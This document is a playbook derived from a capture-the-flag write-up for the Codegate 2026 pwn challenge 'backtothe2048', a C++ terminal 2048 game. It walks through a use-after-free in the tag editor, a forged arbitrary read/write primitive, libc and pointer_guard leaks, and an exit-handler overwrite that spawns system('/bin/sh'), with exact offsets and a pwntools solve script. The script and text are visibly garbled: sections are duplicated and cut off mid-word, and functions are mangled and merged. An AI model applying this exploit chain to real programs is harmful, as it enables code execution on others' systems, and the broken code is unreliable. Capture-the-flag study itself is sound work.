# pwn/backtothe2048

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DBA543F4AA9F2F72`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: pwn/backtothe2048.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/backtothe2048.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

This is a C++ TUI 2048 game, and the bug is in the record/tag editor. With some inspection of the code, the useful structure facts are: A folder contains records. A record contains a tag vector. Tag entries are walked in 0x20 byte steps in the tag-editor render path, so a tag row is effectively a 3-qword object from the exploit’s point of view. The tag editor keeps state for “currently editing tag”. The vulnerability is: Start editing a tag. Mutate the tag vector so std::vector reallocates. The “editing” state is not refreshed. Saving the edit later writes through a dangling pointer/reference. That gives a exploit chain: 1. Use the stale edit pointer to corrupt another tag row. 2. Turn one tag row into a reusable 24-byte arbitrary read/write primitive. 3. Leak libc through unsorted-bin metadata. 4. Leak exit_funcs and recover glibc’s pointer_guard. 5. Overwrite an exit handler with syste

## Concept

This is a C++ TUI 2048 game, and the bug is in the record/tag editor. With some inspection of the code, the useful structure facts are: A folder contains records. A record contains a tag vector. Tag entries are walked in 0x20 byte steps in the tag-editor render path, so a tag row is effectively a 3-qword object from the exploit’s point of view. The tag editor keeps state for “currently editing tag”. The vulnerability is: Start editing a tag. Mutate the tag vector so std::vector reallocates. The “editing” state is not refreshed. Saving the edit later writes through a dangling pointer/reference. That gives a exploit chain: 1. Use the stale edit pointer to corrupt another tag row. 2. Turn one tag row into a reusable 24-byte arbitrary read/write primitive. 3. Leak libc through unsorted-bin metadata. 4. Leak exit_funcs and recover glibc’s pointer_guard. 5. Overwrite an exit handler with syste

## Objective

Reproduce the documented solution for pwn/backtothe2048 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Pin the exact runtime first
- 2. Find the stale-edit bug and get the first heap leak
- 3. Turn the stale edit into a reusable 24-byte arbitrary read/write
- 4. Leak libc through a freed tag-vector chunk in unsorted bin

## Tools

python, pwntools, gdb, checksec

## Phases

### analysis: 1. Pin the exact runtime first

The exact libraries used by the final exploit came from the pinned image in Dockerfile. The offsets used in the solve were: Must use these offset for this specific challenge setup because they change across system builds.

**Expected:** libc:
  main_arena unsorted fd  : 0x203b20
  __tunable_get_val@got   : 0x202d28
  __exit_funcs            : 0x203680
  environ                 : 0x20ad58
  system                  : 0x58750
  "/bin/sh"               : 0x1cb42f

ld.so:
  __tunable_get_val       : 0x15c10
  _r_debug                : 0x39128

libstdc++:
  std::ios_base::Init dtor: 0xcf9d0

### analysis: 2. Find the stale-edit bug and get the first heap leak

The bug comes from the tag editor holding onto a tag being edited even after the vector holding tags is reallocated. The first reliable sequence is: 1. Create record a. 2. Create record b. 3. Open a’s tags. 4. Add tag A. 5. Start editing tag A. 6. Add tag B. a.tags originally has one element, adding B forces std::vector growth so the old tag storage is freed while the edit state still points at the old storage. Now re-use that freed chunk with b: 1. Open b’s tags. 2. Add a 24-byte tag ("Q" * 24)

**Expected:** Btag = Q + 0x80

### analysis: 3. Turn the stale edit into a reusable 24-byte arbitrary read/write

Once Btag is known, the rest of the exploit reuses the same stale-edit pattern with fresh helper records. The reusable idea is: 1. Create a fresh pair of helper records, pXXa and pXXb. 2. In pXXa, create the same dangling “currently editing tag” condition. 3. In pXXb, make the freed chunk get reused. 4. Use the stale save from pXXa to rewrite pXXb’s selected tag row. The forged 24-byte row is treated as: That gives two very strong primitives. Arbitrary read: Forge (addr, 0x18, 0x18) into the sel

**Expected:** [ pointer ][ size ][ capacity ]

### analysis: 4. Leak libc through a freed tag-vector chunk in unsorted bin

After the first write primitive is working, the exploit bootstraps a stable helper record directly after b. In the script that helper becomes record c. The goal is to free a large std::vector backing store so its first qword becomes the unsorted-bin fd pointer. The exact path is: 1. c already has two tags from the helper setup (C and D). 2. Add 62 more tags. That makes: Each tag entry is 0x20 bytes, so the backing array is: 3. Add one more tag (Y). 4. std::vector reallocates. 5. The old 0x800 ch

```python
UNSORTED_MAIN_ARENA_OFF = 0x203B20
```

**Expected:** 2 existing + 62 new = 64 total tags
...
64 * 0x20 = 0x800 bytes
...
CVEC_OFF_FROM_BTAG = 0x110
...
fd = main_arena + 0x203b20
...
libc_base = fd - 0x203b20

### analysis: 5. Leak `__exit_funcs`

With arbitrary read and a libc base, the next target is glibc’s exit-function list: Reading libc_base + 0x203680 yields the head pointer of exit_funcs. The solve then reads the first 24 bytes of that head: idx tells us how many active slots are in the head block. The chosen slot is: Reading that slot yields: This is the final control target, but the function pointer is glibc-mangled, so we need pointer_guard first.

```python
EXIT_FUNCS_PTR_OFF = 0x203680
```

**Expected:** [ next ][ idx ][ first_flavor ]
...
exit_slot = exit_head + 0x10 + 0x20 * (idx - 1)
...
[ flavor ][ encoded_function ][ arg ]

### exploitation: 6. Recover `pointer_guard` without guessing

On modern glibc, exit-handler function pointers are mangled like this: So to overwrite an exit handler correctly, we need the real guard. The clean way used in the solve is: 1. Leak a libc GOT entry that points into ld.so. 2. Recover ld base. 3. Walk link_map. 4. Identify the existing encoded exit handler from libstdc++. 5. Use its known real address to solve for guard. The exact path: 1. Read libc + 0x202d28, the GOT slot for tunable_get_val. 2. Subtract 0x15c10 to get ld base. 3. Read _r_debug

```python
ptr_mangle(ptr, guard)   = rol64(ptr ^ guard, 0x11)
ptr_demangle(ptr, guard) = ror64(ptr, 0x11) ^ guard
```

**Expected:** libstdcpp_base + 0xcf9d0

### exploitation: 6. Recover `pointer_guard` without guessing (command 2)

On modern glibc, exit-handler function pointers are mangled like this: So to overwrite an exit handler correctly, we need the real guard. The clean way used in the solve is: 1. Leak a libc GOT entry that points into ld.so. 2. Recover ld base. 3. Walk link_map. 4. Identify the existing encoded exit handler from libstdc++. 5. Use its known real address to solve for guard. The exact path: 1. Read libc + 0x202d28, the GOT slot for tunable_get_val. 2. Subtract 0x15c10 to get ld base. 3. Read _r_debug

```python
expected = libstdcpp_base + 0xCF9D0
pointer_guard = ror64(encoded_slot, 0x11) ^ expected
```

**Expected:** libstdcpp_base + 0xcf9d0

### analysis: 7. Overwrite an exit handler with `system("/bin/sh")`

At this point we have: libc_base pointer_guard exit_slot So the final overwrite is: Where: Why flavor 4: We keep the slot in the same cxa_atexit style the process is already using. We only replace the first 24 bytes of the slot and leave the remaining dso-handle field untouched. After that, just return to the main menu and quit. exit() walks exit_funcs, glibc demangles the overwritten function pointer, and the process executes:

```python
payload = pack3(
    4,
    ptr_mangle(libc_base + SYSTEM_OFF, pointer_guard),
    libc_base + BINSH_OFF,
)
```

**Expected:** system("/bin/sh")

### analysis: 7. Overwrite an exit handler with `system("/bin/sh")` (command 2)

At this point we have: libc_base pointer_guard exit_slot So the final overwrite is: Where: Why flavor 4: We keep the slot in the same cxa_atexit style the process is already using. We only replace the first 24 bytes of the slot and leave the remaining dso-handle field untouched. After that, just return to the main menu and quit. exit() walks exit_funcs, glibc demangles the overwritten function pointer, and the process executes:

```python
SYSTEM_OFF = 0x58750
BINSH_OFF  = 0x1CB42F
```

**Expected:** system("/bin/sh")

### exploitation: Final Solve

Run it like this:

```python
#!/usr/bin/env python3
from pwn import *
import os
import struct
import time

context.binary = ELF("./for_user/deploy/prob", checksec=False)
context.log_level = "info"
context.terminal = ["bash", "-lc"]

IO_DELAY = 0.02

LIBC = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

UP = b"\x1b[A"
DOWN = b"\x1b[B"

UNSORTED_MAIN_ARENA_OFF = 0x203B20
LIBC_TUNABLE_GOT_OFF = 0x202D28
EXIT_FUNCS_PTR_OFF = 0x203680
ENVIRON_OFF = 0x20AD58
SYSTEM_OFF = 0x58750
BINSH_OFF = 0x1CB42F

LD_TUNABLE_GET_VAL_OFF = 0x15C10
LD_R_DEBUG_OFF = 0x39128

CVEC_OFF_FROM_BTAG = 0x110
LIBSTDCXX_IOS_DTOR_OFF = 0xCF9D0

class BadByte(Exception):
    pass

def rol64(x, r):
    return ((x > (64 - r))

def ror64(x, r):
    return (x >> r) | ((x  0:
        send(io, DOWN * n)

def up(io, n=1):
    if n > 0:
        send(io, UP * n)

def pair_first_idx(pair_num):
    return 2 + pair_num * 2

def pair_names(pair_num):
    return f"p{pair_num:02d}a".encode(), f"p{pair_num:02d}b".encode()

def parse_tag_row24(blob: bytes):
    tag_pos = blob.rfind(b"TAG EDITOR")
    if tag_pos != -1:
        blob = blob[tag_pos:]
    marker = b"\xe2\x96\xba 1   "
    pos = blob.rfind(marker)
    if pos != -1 and pos + len(marker) + 24 <= len(blob):
        return blob[pos + len(marker) : pos + len(marker) + 24]
    return None

def parse_latest_tag_row24(blob: bytes):
    tag_pos = blob.rfind(b"TAG EDITOR")
    if tag_pos != -1:
        blob = blob[tag_pos:]
    marker = b"\xe2\x96\xba 1   "
    pos = blob.rfind(marker)
    if pos == -1:
        return None, False
    end = pos + len(marker) + 24
    if end <= len(blob):
        return blob[pos + len(marker) : end], True
    return None, True

def heapish(x):
    return 0x500000000000 <= x < 0x800000000000 and (x & 0xF) == 0

def find_stage1_q(blob: bytes):
    row, _ = parse_latest_tag_row24(blob)
    if row is not None:
        q0, q1, q2 = unpack3(row)
        if heapish(q0) and q1 <= 0x100 and q2 <= 0x100:
            return q0
    candidates = []
    for off in range(0, max(0, len(blob) - 24)):
        q0, q1, q2 = unpack3(blob[off : off + 24])
        if heapish(q0) and q1 <= 0x100 and q2 <= 0x100:
            candidates.append((off, q0, q1, q2))
    if not candidates:
        raise RuntimeError("failed to find stage1 heap leak")
    return candidates[-1][1]

class Solver:
    def __init__(self, io):
        self.io = io
        self.next_pair = 0
        self.btag = None
        self.libc_base = None
        self.ld_base = None
        self.main_map = None
        self.pointer_guard = None
        self.exit_head = None
        self.exit_slot = None
        self.exit_idx = None
        self.guard_slot = None
        self.guard_slot_enc = None
        self.exit_slot_flavor = None
        self.exit_slot_enc = No
```

### exploitation: Final Solve (command 2)

Run it like this:

```bash
python3 solve.py --host {target_ip} --port 36202 --delay 0.12 --attempts 1
```

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `pwn/backtothe2048.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/backtothe2048.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
